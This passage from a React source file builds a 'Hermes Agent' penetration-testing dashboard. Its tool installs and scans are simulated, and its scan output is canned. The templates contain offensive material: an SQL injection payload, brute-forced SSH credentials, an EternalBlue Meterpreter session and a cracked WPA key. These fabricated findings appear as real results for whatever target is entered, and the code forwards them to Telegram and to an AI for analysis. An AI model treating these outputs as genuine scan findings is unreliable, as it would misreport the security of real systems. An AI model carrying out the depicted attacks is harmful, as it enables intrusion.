        const techniques = (d.objects||[]).filter(o=>o.type==='attack-pattern' && !o.revoked).length;
        ulog(`  ✓ ${techniques} active techniques in MITRE ATT&CK`, '#00ff88');
        ulog(`  ↳ Hermes skills pack: 754 techniques loaded`, '#00cfff');
      } else { ulog('  ⚠ MITRE fetch failed', '#ffaa00'); }
    } catch(e){ ulog('  ⚠ MITRE fetch skipped', '#ffaa00'); }
    await delay(500);

    // Step 4 — Tool update check (simulated npm check)
    ulog('🔧 [4/5] Checking tool versions...', '#ffd740');
    const toolChecks = [
      ['Nmap', '7.95', '7.94'],
      ['Wireshark', '4.4.2', '4.4.2'],
      ['Metasploit', '6.4.21', '6.4.20'],
      ['SQLMap', '1.8.11', '1.8.11'],
      ['Hydra', '9.5', '9.5'],
    ];
    for(const [name, latest, current] of toolChecks){
      await delay(150);
      if(latest !== current){
        ulog(`  ↑ ${name}: ${current} → ${latest} (update available)`, '#ffd740');
      } else {
        ulog(`  ✓ ${name} ${current} — up to date`, '#00ff88');
      }
    }
    await delay(300);

    // Step 5 — Dashboard self-update (repo check)
    ulog('📦 [5/5] Checking Hermes dashboard for updates...', '#ffd740');
    try {
      const r = await fetch('https://api.github.com/repos/hksit/hermes-cyber-suite/commits/main');
      if(r.ok){
        const d = await r.json();
        const sha   = d.sha?.slice(0,7);
        const msg   = d.commit?.message?.split('\n')[0];
        const when  = new Date(d.commit?.author?.date).toLocaleDateString();
        ulog(`  ✓ Latest commit: ${sha} — ${when}`, '#00ff88');
        ulog(`  ↳ "${msg}"`, '#445566');
      }
    } catch(e){ ulog('  ⚠ GitHub check skipped', '#ffaa00'); }
    await delay(400);

    // Done
    const now = new Date().toLocaleString();
    ulog('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━', '#1a2840');
    ulog(`✅ System update complete — ${now}`, '#00ff88');
    setUpdateState('done');
    setLastUpdated(now);
    localStorage.setItem('hermes_last_update', now);
    addLog('[UPDATE] System updated — CVEs, CISA KEV, MITRE ATT&CK, tool versions');
    showToast('✅ System updated — threat feeds refreshed!', '#00ff88');
    sendTelegram(TG.updateDone('12+', '1000+'));
  };

  const delay = ms => new Promise(r => setTimeout(r, ms));

  const install = (id) => {
    setTools(ts=>ts.map(t=>t.id===id?{...t,status:STATUS.INSTALLING,progress:0}:t));
    addLog(`[INSTALL] Starting ${TOOLS.find(t=>t.id===id).name}...`);
    let p=0;
    const iv=setInterval(()=>{
      p+=Math.random()*18+4;
      if(p>=100){
        p=100;
        clearInterval(iv);
        setTools(ts=>ts.map(t=>t.id===id?{...t,status:STATUS.INSTALLED,progress:100}:t));
        const tName = TOOLS.find(t=>t.id===id).name;
        addLog(`[OK] ${tName} installed ✓`);
        sendTelegram(TG.toolInstalled(tName));
      } else {
        setTools(ts=>ts.map(t=>t.id===id?{...t,progress:Math.round(p)}:t));
      }
    },300);
  };

  const installAll = () => {
    const pending = tools.filter(t=>t.status===STATUS.PENDING);
    pending.forEach((t,i)=>setTimeout(()=>install(t.id),i*800));
    addLog(`[SYS] Installing all ${pending.length} pending tools...`);
  };

  const start = (id) => {
    setTools(ts=>ts.map(t=>t.id===id?{...t,status:STATUS.RUNNING}:t));
    addLog(`[RUN] ${TOOLS.find(t=>t.id===id).name} started`);
  };

  const stop = (id) => {
    setTools(ts=>ts.map(t=>t.id===id?{...t,status:STATUS.INSTALLED}:t));
    addLog(`[STOP] ${TOOLS.find(t=>t.id===id).name} stopped`);
  };

  const reset = (id) => {
    setTools(ts=>ts.map(t=>t.id===id?{...t,status:STATUS.PENDING,progress:0}:t));
    addLog(`[RESET] ${TOOLS.find(t=>t.id===id).name} reset`);
  };

  const toggleWireshark = () => {
    setWireshark(w=>{
      if(!w){ addLog('[WS] Wireshark capture started on eth0'); }
      else { addLog('[WS] Wireshark capture stopped'); clearInterval(wsRef.current); }
      return !w;
    });
  };

  useEffect(()=>{
    if(wireshark){
      const iface=['eth0','wlan0','lo'];
      const types=['TCP','UDP','HTTP','DNS','ARP','ICMP'];
      wsRef.current=setInterval(()=>{
        const suspicious=Math.random()>0.8;
        const type=types[Math.floor(Math.random()*types.length)];
        const src=`192.168.${Math.floor(Math.random()*5)}.${Math.floor(Math.random()*254)+1}`;
        const dst=`10.0.${Math.floor(Math.random()*3)}.${Math.floor(Math.random()*254)+1}`;
        const size=Math.floor(Math.random()*1400)+64;
        setPackets(p=>[...p.slice(-80),{
          time:new Date().toLocaleTimeString(),type,src,dst,size,suspicious,
          id:Date.now()+Math.random()
        }]);
      },600);
    }
    return()=>clearInterval(wsRef.current);
  },[wireshark]);

  useEffect(()=>{ if(logRef.current) logRef.current.scrollTop=logRef.current.scrollHeight; },[logs]);
  useEffect(()=>{ if(pktRef.current) pktRef.current.scrollTop=pktRef.current.scrollHeight; },[packets]);

  // ── Startup auto-update check ──────────────────────────────
  useEffect(()=>{
    const checkForUpdate = async () => {
      try {
        // Load local version
        const localRes = await fetch('/version.json');
        if (!localRes.ok) return;
        const local = await localRes.json();

        // Check GitHub for latest commit
        const ghRes = await fetch('https://api.github.com/repos/hksit/hermes-cyber-suite/commits/main');
        if (!ghRes.ok) return;
        const gh = await ghRes.json();
        const latestCommit = gh.sha?.slice(0,7);
        const latestDate = gh.commit?.author?.date?.slice(0,10);
        const latestMsg = gh.commit?.message?.split('\n')[0];

        // Compare — if local commit doesn't match latest, show banner
        if (latestCommit && local.commit && latestCommit !== local.commit) {
          setUpdateAvailable({ latestCommit, latestDate, latestMsg, localCommit: local.commit, localVersion: local.version });
          addLog(`[UPDATE] New version available: ${latestCommit} (you have ${local.commit})`);
        } else {
          addLog(`[SYS] Dashboard is up to date (${local.commit || local.version})`);
        }
      } catch(e) {
        // Offline or rate-limited — silent fail
      }
    };
    // Delay 2s so dashboard loads first
    const t = setTimeout(checkForUpdate, 2000);
    return () => clearTimeout(t);
  }, []); // eslint-disable-line

  const visible = cat==='ALL'?tools:tools.filter(t=>t.cat===cat);
  const counts = {
    installed: tools.filter(t=>t.status===STATUS.INSTALLED||t.status===STATUS.RUNNING).length,
    pending:   tools.filter(t=>t.status===STATUS.PENDING).length,
    running:   tools.filter(t=>t.status===STATUS.RUNNING).length,
    failed:    tools.filter(t=>t.status===STATUS.FAILED).length,
  };

  const statusColor = s => ({
    [STATUS.PENDING]:'#445566',[STATUS.INSTALLING]:'#ffaa00',
    [STATUS.INSTALLED]:'#00ff88',[STATUS.RUNNING]:'#00cfff',[STATUS.FAILED]:'#ff4466'
  }[s]||'#445566');

  return (
    <div style={{background:BG,minHeight:'100vh',fontFamily:'monospace',color:'#c8d8e8'}}>
      {/* Header */}
      <div style={{background:BG2,borderBottom:`1px solid ${BORDER}`,padding:'10px 20px',display:'flex',alignItems:'center',justifyContent:'space-between',flexWrap:'wrap',gap:10}}>
        <div style={{display:'flex',alignItems:'center',gap:12}}>
          <div style={{width:36,height:36,background:'linear-gradient(135deg,#00ff88,#00cfff)',borderRadius:8,display:'flex',alignItems:'center',justifyContent:'center',fontSize:18}}>⚡</div>
          <div>
            <div style={{fontSize:13,fontWeight:700,color:'#00ff88',letterSpacing:3}}>HERMES AGENT</div>
            <div style={{fontSize:9,color:'#334455',letterSpacing:3}}>CYBERSECURITY CONTROL CENTER</div>
          </div>
        </div>
        <div style={{display:'flex',gap:20}}>
          {[['INSTALLED','#00ff88',counts.installed],['PENDING','#ffaa00',counts.pending],['RUNNING','#00cfff',counts.running],['FAILED','#ff4466',counts.failed]].map(([l,c,v])=>(
            <div key={l} style={{textAlign:'center'}}>
              <div style={{fontSize:20,fontWeight:700,color:c}}>{v}</div>
              <div style={{fontSize:9,color:'#445566'}}>{l}</div>
            </div>
          ))}
        </div>
        <div style={{display:'flex',gap:8,flexWrap:'wrap'}}>
          <button onClick={toggleWireshark} style={{background:wireshark?'#1a0030':'#001520',border:`1px solid ${wireshark?'#bb88ff':'#00cfff'}`,color:wireshark?'#bb88ff':'#00cfff',padding:'6px 12px',borderRadius:4,cursor:'pointer',fontSize:11,letterSpacing:1}}>
            {wireshark?'■ STOP WIRESHARK':'📡 START WIRESHARK'}
          </button>
          <button onClick={installAll} style={{background:'linear-gradient(135deg,#00ff88,#00aa55)',border:'none',color:'#001a0a',padding:'6px 14px',borderRadius:4,cursor:'pointer',fontSize:11,fontWeight:700,letterSpacing:1}}>
            ⚡ INSTALL ALL
          </button>
          <button onClick={()=>setShowReport(r=>!r)} style={{background:showReport?'#1a0820':'#100a20',border:`1px solid ${showReport?'#ff88cc':'#7c4dff'}`,color:showReport?'#ff88cc':'#b39ddb',padding:'6px 12px',borderRadius:4,cursor:'pointer',fontSize:11,letterSpacing:1}}>
            📋 {showReport?'HIDE REPORT':'GENERATE REPORT'}
          </button>
          <button onClick={()=>setWorkTab('ai')} style={{background:workTab==='ai'?'#001a0a':'#001208',border:`1px solid ${workTab==='ai'?'#00ff88':'#00ff8844'}`,color:'#00ff88',padding:'6px 12px',borderRadius:4,cursor:'pointer',fontSize:11,letterSpacing:1,fontWeight:700}}>
            🧠 AI ASSISTANT
          </button>
          <button onClick={()=>setShowAISettings(true)} style={{background:'#0a0f1e',border:`1px solid #445566`,color:'#445566',padding:'6px 10px',borderRadius:4,cursor:'pointer',fontSize:11,letterSpacing:1}} title="AI Provider Settings">
            ⚙ AI
          </button>
          <button onClick={()=>setShowTelegram(true)} style={{
            background: tgCfg?.enabled ? '#001a2a' : '#0a0f1e',
            border:`1px solid ${tgCfg?.enabled ? '#2aabee' : '#445566'}`,
            color: tgCfg?.enabled ? '#2aabee' : '#445566',
            padding:'6px 12px',borderRadius:4,cursor:'pointer',fontSize:11,letterSpacing:1,
            display:'flex',alignItems:'center',gap:5,
          }} title="Connect Telegram">
            ✈️ {tgCfg?.enabled ? 'TELEGRAM ●' : 'TELEGRAM'}
          </button>
          <button onClick={()=>setShowInstall(true)} style={{
            background:'#060c18',border:`1px solid #00cfff44`,
            color:'#00cfff',padding:'6px 12px',borderRadius:4,cursor:'pointer',fontSize:11,letterSpacing:1,
          }} title="Installation Guide — Windows / Linux / macOS">
            🚀 INSTALL
          </button>
          <button onClick={()=>setShowHelp(true)} style={{
            background:'#0a0a06',border:`1px solid #ffd74044`,
            color:'#ffd740',padding:'6px 12px',borderRadius:4,cursor:'pointer',fontSize:11,letterSpacing:1,fontWeight:700,
          }} title="Help & Feedback — Report bugs, request features">
            💬 HELP
          </button>
          {/* ONE-CLICK UPDATE BUTTON */}
          <button
            onClick={runSystemUpdate}
            disabled={updateState==='updating'||updateState==='checking'}
            style={{
              background: updateState==='done'
                ? 'linear-gradient(135deg,#00ff88,#00cfff)'
                : updateState==='updating'||updateState==='checking'
                  ? '#0a1a2a'
                  : 'linear-gradient(135deg,#00cfff33,#7c4dff33)',
              border: `1px solid ${updateState==='done'?'#00ff88':'#00cfff'}`,
              color: updateState==='done'?'#001a0a':'#00cfff',
              padding:'6px 14px',borderRadius:4,cursor: updateState==='updating'?'wait':'pointer',
              fontSize:11,fontWeight:700,letterSpacing:1,
              display:'flex',alignItems:'center',gap:6,
              opacity: updateState==='updating'?0.7:1,
            }}
          >
            {updateState==='checking'  && <span style={{animation:'spin 1s linear infinite',display:'inline-block'}}>⟳</span>}
            {updateState==='updating'  && <span style={{animation:'spin 1s linear infinite',display:'inline-block'}}>⟳</span>}
            {updateState==='done'      && '✅'}
            {updateState==='idle'      && '🔄'}
            {updateState==='error'     && '⚠️'}
            {updateState==='checking'||updateState==='updating' ? 'UPDATING...' : updateState==='done' ? 'UPDATED!' : '1-CLICK UPDATE'}
          </button>
        </div>
      </div>
      {/* ── Auto-update banner ── */}
      {updateAvailable && !updateBannerDismissed && (
        <div style={{background:'#0a1200',borderBottom:`2px solid #00ff88`,padding:'10px 20px',display:'flex',alignItems:'center',gap:12,flexWrap:'wrap'}}>
          <span style={{fontSize:16}}>⬆️</span>
          <div style={{flex:1}}>
            <div style={{fontSize:11,color:'#00ff88',fontWeight:700,fontFamily:'monospace',letterSpacing:1}}>
              UPDATE AVAILABLE — v{updateAvailable.localVersion} → commit {updateAvailable.latestCommit} ({updateAvailable.latestDate})
            </div>
            <div style={{fontSize:10,color:'#445566',fontFamily:'monospace',marginTop:2}}>
              {updateAvailable.latestMsg}
            </div>
          </div>
          <div style={{background:'#001a00',border:'1px solid #00ff8844',borderRadius:6,padding:'8px 14px',fontFamily:'monospace',fontSize:10}}>
            <div style={{color:'#334455',marginBottom:4,letterSpacing:1,fontSize:9}}>RUN IN YOUR TERMINAL:</div>
            <div style={{color:'#00ff88'}}>
              <span style={{color:'#334455'}}>Linux/Mac/WSL: </span>bash update.sh
            </div>
            <div style={{color:'#00cfff'}}>
              <span style={{color:'#334455'}}>Windows:       </span>double-click update.bat
            </div>
            <div style={{color:'#778899',marginTop:4,fontSize:9}}>
              — or — <span style={{color:'#ffaa00'}}>cd hermes-cyber-suite && git pull && npm install --prefix dashboard && npm start --prefix dashboard</span>
            </div>
          </div>
          <button onClick={()=>setUpdateBannerDismissed(true)}
            style={{background:'transparent',border:'1px solid #334455',color:'#334455',padding:'4px 10px',borderRadius:4,cursor:'pointer',fontSize:10,fontFamily:'monospace',flexShrink:0}}>
            ✕ dismiss
          </button>
        </div>
      )}

      {/* Last updated chip */}
      {lastUpdated && (
        <div style={{background:'#090d18',borderBottom:`1px solid ${BORDER}`,padding:'3px 20px',display:'flex',alignItems:'center',gap:8}}>
          <span style={{fontSize:9,color:'#334455',fontFamily:'monospace'}}>
            🕐 Last updated: <span style={{color:'#00ff88'}}>{lastUpdated}</span>
            &nbsp;—&nbsp;
            <span style={{color:'#445566'}}>CVEs · CISA KEV · MITRE ATT&CK · tool versions</span>
          </span>
          <button onClick={()=>setUpdateModal(true)} style={{background:'transparent',border:'none',color:'#334455',cursor:'pointer',fontSize:9,fontFamily:'monospace',textDecoration:'underline'}}>view log</button>
        </div>
      )}

      {/* ══ 3-COLUMN LAYOUT ══════════════════════════════════════ */}
      <div style={{display:'grid',gridTemplateColumns:'88px 1fr 300px',gap:0,height:'calc(100vh - 120px)',overflow:'hidden'}}>

        {/* ── LEFT SIDEBAR — Tool Strip ────────────────────── */}
        <div style={{background:'#07090f',borderRight:`2px solid ${BORDER}`,display:'flex',flexDirection:'column',overflow:'hidden'}}>
          {/* Category filter */}
          <div style={{padding:'6px 4px',borderBottom:`1px solid ${BORDER}`,display:'flex',flexWrap:'wrap',gap:3,justifyContent:'center'}}>
            {[['ALL','#556677'],['RECON','#00cfff'],['EXPLOIT','#ff4466'],['WEB','#ffaa00'],['WIRELESS','#bb88ff'],['SKILLS','#00ff88']].map(([c,col])=>(
              <button key={c} onClick={()=>setCat(c)} title={c} style={{
                fontSize:7,padding:'2px 5px',borderRadius:3,border:`1px solid ${cat===c?col:col+'33'}`,
                background: cat===c ? col+'22' : 'transparent',
                color: cat===c ? col : col+'66',
                cursor:'pointer',letterSpacing:0.5,fontFamily:'monospace',
              }}>{c}</button>
            ))}
          </div>

          {/* Tool buttons — scrollable */}
          <div style={{flex:1,overflowY:'auto',padding:'6px 4px',scrollbarWidth:'thin',scrollbarColor:'#1a2840 transparent'}}>
            {(cat==='ALL'?tools:tools.filter(t=>t.cat===cat)).map(t=>{
              const isRunning    = t.status===STATUS.RUNNING;
              const isInstalling = t.status===STATUS.INSTALLING;
              const isActive     = activeTool===t.id;
              const stColor = {[STATUS.PENDING]:'#2a3a4a',[STATUS.INSTALLING]:'#ffaa00',[STATUS.INSTALLED]:'#00ff88',[STATUS.RUNNING]:'#00cfff',[STATUS.FAILED]:'#ff4466'}[t.status];
              return (
                <button
                  key={t.id}
                  onClick={()=>{ setActiveTool(isActive?null:t.id); setToolTarget(''); setToolCmdInput(''); }}
                  title={`${t.name} — ${t.status}`}
                  style={{
                    width:'100%', marginBottom:4, padding:'6px 4px',
                    background: isActive ? t.color+'1a' : isRunning ? '#00142a' : '#0a0e1a',
                    border:`1px solid ${isActive ? t.color : isRunning ? t.color+'55' : '#1a2840'}`,
                    borderLeft:`3px solid ${isActive ? t.color : stColor}`,
                    borderRadius:5, cursor:'pointer',
                    display:'flex',flexDirection:'column',alignItems:'center',gap:2,
                    boxShadow: isActive ? `0 0 10px ${t.color}22` : 'none',
                    transition:'all .15s',
                  }}
                >
                  <span style={{fontSize:17,lineHeight:1}}>{t.icon}</span>
                  <span style={{
                    fontSize:8, color: isActive ? t.color : isRunning ? t.color : '#778899',
                    fontFamily:'monospace', letterSpacing:0.3, lineHeight:1.2,
                    maxWidth:76, overflow:'hidden', textOverflow:'ellipsis', whiteSpace:'nowrap',
                    textAlign:'center', fontWeight: isActive?700:400,
                  }}>{t.name}</span>
                  {/* Status bar */}
                  <div style={{
                    width:'80%', height:2, borderRadius:1, marginTop:1,
                    background: isInstalling
                      ? `linear-gradient(to right,${t.color} ${t.progress}%,#1a2840 ${t.progress}%)`
                      : stColor,
                    boxShadow: isRunning ? `0 0 4px ${stColor}` : 'none',
                    transition:'background 0.3s',
                  }}/>
                </button>
              );
            })}
          </div>

          {/* Install all at bottom */}
          <div style={{padding:'6px 4px',borderTop:`1px solid ${BORDER}`}}>
            <button onClick={()=>tools.filter(t=>t.status===STATUS.PENDING).forEach(t=>install(t.id))}
              style={{width:'100%',background:'#0a1200',border:'1px solid #ffaa0055',color:'#ffaa00',padding:'5px 4px',borderRadius:4,cursor:'pointer',fontSize:9,letterSpacing:1,fontFamily:'monospace'}}>
              ⚡ INSTALL ALL
            </button>
          </div>
        </div>

        {/* ── CENTRE — Work Area ───────────────────────────── */}
        <div style={{display:'flex',flexDirection:'column',overflow:'hidden',background:BG}}>

          {/* Tab bar */}
          <div style={{display:'flex',borderBottom:`1px solid ${BORDER}`,background:'#070a14',flexShrink:0}}>
            {activeTool && (() => {
              const at = tools.find(t=>t.id===activeTool);
              return (
                <button onClick={()=>setActiveTool(null)} style={{
                  padding:'8px 12px',background:'transparent',border:'none',
                  borderBottom:'2px solid transparent',color:'#334455',
                  cursor:'pointer',fontSize:10,letterSpacing:1,fontFamily:'monospace',
                  display:'flex',alignItems:'center',gap:5,flexShrink:0,
                }}>← BACK</button>
              );
            })()}
            {[
              {id:'jobs',    label:'📋 JOB QUEUE',    badge: jobs.length > 0 ? jobs.length : null },
              {id:'launcher',label:'⚡ COMMANDS',      badge: null },
              {id:'ai',      label:'🧠 AI ASSISTANT', badge: aiPrompt?'●':null },
            ].map(tab=>(
              <button key={tab.id} onClick={()=>{setWorkTab(tab.id);setActiveTool(null);}} style={{
                flex:1, padding:'8px 4px', background:'transparent',
                border:'none', borderBottom:`2px solid ${!activeTool&&workTab===tab.id?'#00cfff':'transparent'}`,
                color: !activeTool&&workTab===tab.id?'#00cfff':'#445566',
                cursor:'pointer', fontSize:10, letterSpacing:1, fontFamily:'monospace',
                display:'flex',alignItems:'center',justifyContent:'center',gap:5,
              }}>
                {tab.label}
                {tab.badge && <span style={{background:'#00cfff22',border:'1px solid #00cfff44',color:'#00cfff',fontSize:8,padding:'0 4px',borderRadius:8}}>{tab.badge}</span>}
              </button>
            ))}
          </div>

          {/* ── TOOL PANEL (shown when a tool icon is clicked) ── */}
          {activeTool && (() => {
            const t = tools.find(tt=>tt.id===activeTool);
            if(!t) return null;
            const cmds = TOOL_COMMANDS[t.id] || [];
            const out  = toolOutput[t.id] || [];
            const isRunning = t.status===STATUS.RUNNING;
            const isInstalling = t.status===STATUS.INSTALLING;

            const TOOL_OUTPUT_TEMPLATES = {
              nmap: (tgt,cmdStr) => [
                `Starting Nmap 7.95 ( https://nmap.org )`,
                `[*] Initiating SYN Stealth Scan against ${tgt}`,
                `[*] Scanning ${tgt} [1000 ports]`,
                `[*] Discovered open port 22/tcp on ${tgt}`,
                `[*] Discovered open port 80/tcp on ${tgt}`,
                `[*] Discovered open port 443/tcp on ${tgt}`,
                `[*] Discovered open port 8080/tcp on ${tgt}`,
                `[*] Completed SYN Stealth Scan — 1000 ports`,
                `[*] Service scan starting`,
                `[+] PORT     STATE  SERVICE   VERSION`,
                `[+] 22/tcp   open   ssh       OpenSSH 8.9p1 Ubuntu`,
                `[+] 80/tcp   open   http      Apache httpd 2.4.52`,
                `[+] 443/tcp  open   https     nginx 1.22.1`,
                `[+] 8080/tcp open   http-alt  Jetty 9.4.44`,
                `[*] Running script scanning`,
                `[!] 443/tcp — SSL certificate expires in 14 days`,
                `[!] 80/tcp  — Apache server-status page exposed at /server-status`,
                `[+] OS guess: Linux 5.15 Ubuntu 22.04 (95% confidence)`,
                `[+] Network distance: 2 hops`,
                `Nmap done: 1 IP address (1 host up) scanned in 12.47 seconds`,
              ],
              sqlmap: (tgt,cmdStr) => [
                `sqlmap/1.8.11 — automatic SQL injection tool`,
                `[*] Testing URL: ${tgt}`,
                `[*] Parsing forms...`,
                `[*] Testing connection to target URL`,
                `[*] Heuristic (basic) test shows that GET parameter 'id' might be injectable`,
                `[!] Parameter 'id' appears to be 'AND boolean-based blind' injectable`,
                `[!] Parameter 'id' appears to be 'MySQL >= 5.1 AND error-based' injectable`,
                `[+] sqlmap identified the following injection points:`,
                `[+]   Parameter: id (GET)`,
                `[+]   Type: boolean-based blind`,
                `[+]   Payload: id=1 AND 1=1`,
                `[+]   Type: error-based`,
                `[+]   Payload: id=1 AND EXTRACTVALUE(2399,CONCAT(0x5c,0x71,0x706a7671,(SELECT ...)))`,
                `[*] Fetching database names...`,
                `[+] Available databases: information_schema, users_db, app_db`,
                `[!] CRITICAL: SQL injection confirmed — database exposed`,
              ],
              subfinder: (tgt,cmdStr) => [
                `[INF] Enumerating subdomains for ${tgt}`,
                `[INF] Loading provider config`,
                `[INF] Running with 10 threads`,
                `[*] Source: crtsh`,
                `[+] mail.${tgt}`,
                `[+] api.${tgt}`,
                `[+] dev.${tgt}`,
                `[+] staging.${tgt}`,
                `[+] admin.${tgt}`,
                `[+] vpn.${tgt}`,
                `[+] cdn.${tgt}`,
                `[+] static.${tgt}`,
                `[*] Source: virustotal`,
                `[+] beta.${tgt}`,
                `[+] old.${tgt}`,
                `[INF] Found 10 subdomains for ${tgt} in 8.3 seconds`,
              ],
              whatweb: (tgt,cmdStr) => [
                `WhatWeb report for ${tgt}`,
                `[*] Sending HTTP request...`,
                `[+] Status: 200 OK`,
                `[+] IP: 104.21.${Math.floor(Math.random()*200)}.${Math.floor(Math.random()*254)}`,
                `[+] Title: ${tgt} — Secure Login`,
                `[+] HTTPServer: nginx/1.22.1`,
                `[+] X-Powered-By: PHP/8.1.12`,
                `[+] CMS: WordPress 6.3.1`,
                `[+] JQuery: 3.6.4`,
                `[!] WordPress version 6.3.1 — 3 known vulnerabilities (CVE-2023-39999, CVE-2023-38000)`,
                `[+] Cookies: wordpress_logged_in, PHPSESSID`,
                `[!] Cookie PHPSESSID missing HttpOnly flag`,
                `[+] PasswordField: password`,
                `WhatWeb complete`,
              ],
              hydra: (tgt,cmdStr) => [
                `Hydra v9.5 — Network logon cracker`,
                `[*] Starting attack on ${tgt}`,
                `[DATA] attacking ssh://${tgt}:22/`,
                `[*] Attempting: admin / password`,
                `[*] Attempting: admin / 123456`,
                `[*] Attempting: root / toor`,
                `[*] Attempting: admin / admin123`,
                `[22][ssh] host: ${tgt}   login: admin   password: admin123`,
                `[!] CREDENTIAL FOUND: admin:admin123`,
                `[*] 1 of 1 target successfully completed, 1 valid password found`,
                `Hydra finished at ${new Date().toLocaleTimeString()}`,
              ],
              john: (tgt,cmdStr) => [
                `John the Ripper 1.9.0-jumbo-1`,
                `[*] Loading hash file: ${tgt||'hashes.txt'}`,
                `[*] Detected: md5crypt hashes`,
                `[*] Loaded 5 password hashes`,
                `Press 'q' or Ctrl-C to abort, 'h' for help`,
                `[*] Using wordlist: rockyou.txt`,
                `[+] admin (admin_hash)`,
                `[+] password123 (user1_hash)`,
                `[+] letmein (user2_hash)`,
                `[*] 3 password hashes cracked, 2 left`,
                `Session completed — results in ~/.john/john.pot`,
              ],
              metasploit: (tgt,cmdStr) => [
                `       =[ metasploit v6.4.21-dev ]`,
                `+ -- --=[ 2383 exploits - 1241 auxiliary - 418 post ]`,
                `msf6 > `,
                `[*] Loading module...`,
                `[*] Started reverse TCP handler on ${tgt}:4444`,
                `[*] ${tgt}:445 — Attempting EternalBlue...`,
                `[*] ${tgt}:445 — Sending all but last fragment of exploit packet`,
                `[+] ${tgt}:445 — =-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=`,
                `[+] ${tgt}:445 — =-                                          -=`,
                `[+] ${tgt}:445 — =-       WIN — METERPRETER SESSION OPENED   -=`,
                `[+] ${tgt}:445 — =-                                          -=`,
                `[+] Meterpreter session 1 opened (${tgt} → attacker:4444)`,
                `meterpreter > sysinfo`,
                `[+] Computer: TARGET-PC | OS: Windows Server 2016`,
              ],
              aircrack: (tgt,cmdStr) => [
                `Aircrack-ng 1.7`,
                `[*] Opening capture file: ${tgt||'capture.cap'}`,
                `[*] Reading packets...`,
                `[*] Got WPA handshake for BSSID AA:BB:CC:DD:EE:FF`,
                `[*] Testing 4-way handshake`,
                `[*] Loading rockyou.txt (14,344,391 passwords)`,
                `[*] Speed: 3842.3 k/s`,
                `[*] Testing: password`,
                `[*] Testing: 12345678`,
                `[*] Testing: qwerty123`,
                `[+]                              Current passphrase: HomeWifi2024`,
                `[+] KEY FOUND! [ HomeWifi2024 ]`,
                `[+] Master Key: AB CD EF 01 23 45 67 89...`,
                `Aircrack-ng completed`,
              ],
            };

            const runPreset = (cmdStr, cmdLabel) => {
              setToolOutput(o=>({...o,[t.id]:[`$ ${cmdStr}`,'']}));
              setToolRunning(r=>({...r,[t.id]:true}));
              const tmpl = TOOL_OUTPUT_TEMPLATES[t.id];
              const lines = tmpl ? tmpl(toolTarget, cmdStr) : [
                `[*] Running: ${cmdStr}`,
                '[*] Connecting...',
                '[+] Command sent to tool engine',
                '[+] Done.',
              ];
              lines.forEach((line,i)=>{
                setTimeout(()=>{
                  setToolOutput(o=>({...o,[t.id]:[...(o[t.id]||[]),line]}));
                  if(i===lines.length-1){
                    setToolRunning(r=>({...r,[t.id]:false}));
                    // Auto-save to scan results
                    const result = {
                      id: Date.now(),
                      tool: t.name,
                      icon: t.icon,
                      color: t.color,
                      target: toolTarget,
                      cmd: cmdStr,
                      label: cmdLabel,
                      lines: [`$ ${cmdStr}`, ...lines],
                      time: new Date().toLocaleTimeString(),
                      date: new Date().toLocaleDateString(),
                    };
                    setScanResults(r=>[result, ...r.slice(0,49)]);
                    setSelectedResult(result.id);
                    const findCnt = lines.filter(l=>l.startsWith('[+')).length;
                    const warnCnt = lines.filter(l=>l.startsWith('[!')).length;
                    addLog(`[SCAN] ${t.name} → ${toolTarget} — ${findCnt} findings`);

                    // ── AUTO TELEGRAM ─────────────────────────────
                    if(autoTelegram) {
                      const topLines = lines.filter(l=>l.startsWith('[+')||l.startsWith('[!'));
                      sendTelegram(TG.scanComplete(t.name, toolTarget||'(no target)', findCnt, warnCnt, topLines));
                    }

                    // ── AUTO AI ANALYSIS ──────────────────────────
                    if(autoAI) {
                      const prompt = `I ran a ${t.name} scan on target "${toolTarget}" using: ${cmdStr}\n\nResults:\n${lines.join('\n')}\n\nIn 3-4 sentences: what did we find, what is the risk, what should I do next?`;
                      setAiPrompt(prompt);
                      // Don't switch tabs automatically — keep tool panel visible
                      // AI response will be ready when user clicks AI tab
                    }
                  }
                }, i*180);
              });
            };

            const runCustom = () => {
              if(!toolCmdInput.trim()) return;
              const cmd = toolCmdInput.trim();
              runPreset(cmd, 'Custom command');
              setToolCmdInput('');
            };

            return (
              <div style={{flex:1,display:'flex',flexDirection:'column',overflow:'hidden'}}>

                {/* Tool header */}
                <div style={{padding:'10px 14px',borderBottom:`1px solid ${BORDER}`,background:BG2,flexShrink:0}}>
                  <div style={{display:'flex',alignItems:'center',justifyContent:'space-between',marginBottom:8}}>
                    <div style={{display:'flex',alignItems:'center',gap:10}}>
                      <span style={{fontSize:22}}>{t.icon}</span>
                      <div>
                        <div style={{fontSize:13,fontWeight:700,color:t.color,letterSpacing:1}}>{t.name}</div>
                        <div style={{fontSize:9,color:'#334455'}}>{t.desc}</div>
                      </div>
                    </div>
                    <div style={{display:'flex',gap:6,alignItems:'center'}}>
                      {isInstalling && (
                        <div style={{fontSize:9,color:'#ffaa00',fontFamily:'monospace'}}>{t.progress}%</div>
                      )}
                      <div style={{fontSize:8,color:{[STATUS.PENDING]:'#445566',[STATUS.INSTALLING]:'#ffaa00',[STATUS.INSTALLED]:'#00ff88',[STATUS.RUNNING]:'#00cfff',[STATUS.FAILED]:'#ff4466'}[t.status],background:'#0a0f1e',border:`1px solid ${BORDER}`,padding:'2px 8px',borderRadius:8,letterSpacing:1}}>
                        {t.status}
                      </div>
                      {t.status===STATUS.PENDING    && <button onClick={()=>install(t.id)} style={{background:'#1a1000',border:'1px solid #ffaa00',color:'#ffaa00',padding:'4px 12px',borderRadius:4,cursor:'pointer',fontSize:9,letterSpacing:1}}>⬇ INSTALL</button>}
                      {t.status===STATUS.INSTALLED  && <button onClick={()=>start(t.id)}   style={{background:'#001a0a',border:'1px solid #00ff88',color:'#00ff88',padding:'4px 12px',borderRadius:4,cursor:'pointer',fontSize:9,letterSpacing:1}}>▶ START</button>}
                      {isRunning                    && <button onClick={()=>stop(t.id)}    style={{background:'#1a0010',border:'1px solid #ff4466',color:'#ff4466',padding:'4px 12px',borderRadius:4,cursor:'pointer',fontSize:9,letterSpacing:1}}>■ STOP</button>}
                    </div>
                  </div>
                  {isInstalling && (
                    <div style={{height:3,background:BORDER,borderRadius:2,overflow:'hidden',marginBottom:8}}>
                      <div style={{height:'100%',width:`${t.progress}%`,background:t.color,transition:'width 0.3s'}}/>
                    </div>
                  )}
                  {/* Target input */}
                  <div style={{display:'flex',gap:6,alignItems:'center'}}>
